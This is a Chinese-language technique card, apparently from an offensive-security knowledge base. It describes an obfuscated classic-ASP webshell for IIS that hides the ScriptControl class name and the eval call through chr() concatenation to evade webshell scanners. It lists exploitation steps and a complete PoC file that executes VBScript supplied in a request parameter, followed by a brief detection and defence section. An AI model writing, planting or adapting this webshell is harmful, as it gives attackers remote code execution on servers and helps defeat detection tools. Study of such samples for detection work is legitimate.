---
id: web-dotnet-iis-asp-scriptcontrol-createobject-addobject-webshell
title: ASP 一句话用 ScriptControl COM 执行 VBScript：Server.CreateObject 拼接隐藏类名 + AddObject 注入 Request/Response 等 + ExecuteStatement，绕过 8 款 Webshell 查杀工具/平台
type: scenario
domain: web
path: web/dotnet/iis
technique: asp-webshell-scriptcontrol-createobject-executestatement-scanner-bypass
tags:
- web
- asp
- iis
- webshell
- av-evasion
- com
- obfuscation
- defense-evasion
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1459
  verified_at: '2026-12-21T06:25:52+08:00'
  notes: 已对照原文核对：Server.CreateObject 拼接隐藏类名（mS+chr(115)+cR...）、Language 拼接、AddObject 注入 Response/Request/Session/Server/Application、ExecuteStatement 拼接 eVAl(request(...)) 均与原文逐段一致（已验算拼出的类名与语句）；原文变量名/密码为作者 ID，已替换为 S/pwd；避开 eval/execute/executeGlobal 三入口的论述与原文一致；查杀产品名/作者名未入卡；domain=web 与 path 首段一致；与既有卡非同链。
url: /docs/web/dotnet/iis/web-dotnet-iis-asp-scriptcontrol-createobject-addobject-webshell/
draft: false
kb_aliases:
- ScriptControl 一句话木马
- MSScriptControl ScriptControl webshell
- CreateObject 拼接类名绕过
- AddObject ExecuteStatement 木马
- ASP CreateObject 免杀
---

## 一句话结论

不用 eval/execute，而用 `server.CreateObject` 创建 ScriptControl COM 对象（类名用字符串拼接与大小写混写成 `"mS"&chr(115)&"cR"&chr(105)&…`），设置 `Language = VBScript`，用 `AddObject` 把 Response/Request/Session/Server/Application 注入脚本控件，再 `ExecuteStatement("eV"&Chr(&0141)&"L"&Chr(40)&…&"request("&chr(34)&"密码"&chr(34)&")")` 拼接后执行。原文的 create-activex-object.asp 以该方式绕过测试的 8 款 Webshell 查杀工具/平台（多款扫描均 0 检出）。

## 原理

- ScriptControl（`MSScriptControl.ScriptControl`）是 Windows 的 COM 脚本控件，可在 ASP 进程内解释 VBScript。把类名、属性名、方法名用 `&` 拼接 `chr()` 拆开（含 `Chr(&0141)` 八进制写法），静态规则匹配不到 `MSScriptControl.ScriptControl`、`Language`、`ExecuteStatement` 等字面。
- `Language` 赋值同样拼接：`cHr(86)&"BsC"&CHR(114)&chr(105)&"PT"` → `VBScript`。
- `AddObject` 把 ASP 内置对象以别名注入脚本控件：`Response`、`"r"&chr(101)&"quEst"`（Request）、`Session`、`Server`、`Application`，使脚本控件内执行的代码能够访问请求等对象。
- `ExecuteStatement` 的参数也逐字拼接：`"eV"&Chr(&0141)&"L"&Chr(40)&"rEqU"&cHr(101)&"St("&chr(34)&"密码"&chr(34)&CHR(41)&")"` → `eVAl(request("密码"))`，请求值作为 VBScript 代码运行。
- 全文围绕 Eval/Execute/ExecuteGlobal 三个“入口函数”做查杀，本方案完全避开这三个关键字。
- 边界：依赖目标主机已注册 ScriptControl COM 组件（原文未讨论 64 位 IIS、组件禁用等环境限制）；原文只给静态扫描截图，未给运行回显。

## 触发条件

- IIS 经典 ASP 站点，可写入 .asp 到可执行目录。
- 目标服务器已注册 ScriptControl COM。
- 目标查杀器主要基于 Eval/Execute 等关键字做静态特征。

## 利用步骤

1. 用 `server.CreateObject` 以拼接字符串创建 ScriptControl 对象。
2. 设置 `Language` 为 VBScript（拼接）。
3. 用 `AddObject` 注入 Response/Request/Session/Server/Application。
4. 用 `ExecuteStatement` 执行拼接出的 `eval(request("密码"))`。
5. 上传 .asp 后，客户端带 `密码` 参数请求（值为 VBScript 代码）。

## PoC

```asp
<%@ language = VBscript %>
<%<!--%^_^%-->
SET S = server.CreateObject("mS"&chr(115)&"cR"&chr(105)&"pTCo"&Chr(110)&Chr(84)&"rOL.Sc"&chr(114)&"IpTCo"&Chr(110)&Chr(84)&"rOL.1") 
S.lANguaGE = cHr(86)&"BsC"&CHR(114)&chr(105)&"PT"
S.AddObject "REsponse", Response 
S.AddObject "r"&chr(101)&"quEst", requesT 
S.AddObject "s"&chr(101)&"ssIon", sessiOn 
S.AddObject "serv"&chr(101)&"r", serVer 
S.AddObject "apPlic"&CHR(97)&"tIon", application 
S.eXECuTeStAtEmENt("eV"&CHr(&0141)&"L"&Chr(40)&"rEqU"&cHr(101)&"St("&chr(34)&"pwd"&chr(34)&CHR(41)&")")
%>
```

（原文变量名与密码为作者 ID，此处变量名改为 `S`、密码改为 `pwd`。）

## 变体与关联

- 同篇其余绕过：`<!--"-->` 注释夹双引号 [[web-dotnet-iis-asp-webshell-html-comment-quote-fuzz-bypass]]、`'%>` 截断 + `<%%>` 垃圾填充 [[web-dotnet-iis-asp-webshell-quote-tag-truncation-garbage-fill-bypass]]、类事件 eval [[web-dotnet-iis-asp-webshell-class-event-eval-bypass]]、Chr 偏移编码 [[web-dotnet-iis-asp-webshell-chr-offset-percent-decode-execute-bypass]]。
- 已有通用 ASP 免杀卡：[[web-dotnet-iis-asp-webshell-execute-obfuscation]]。
- 变体：ScriptControl 执行 JS（JScript 语言）或把 `eval` 换成对请求文本直接 `ExecuteStatement`。

## 检测与防御

- 检测规则覆盖“CreateObject + 字符串拼接类名 + AddObject + ExecuteStatement”组合；对 COM 组件的创建做进程/脚本层监控（IIS 应用池创建 ScriptControl 属异常）。
- 禁用/注销服务器上不需要的 ScriptControl 组件；Web 目录禁止写脚本。
- 语法级/数据流分析（Request → ExecuteStatement）替代关键字正则。
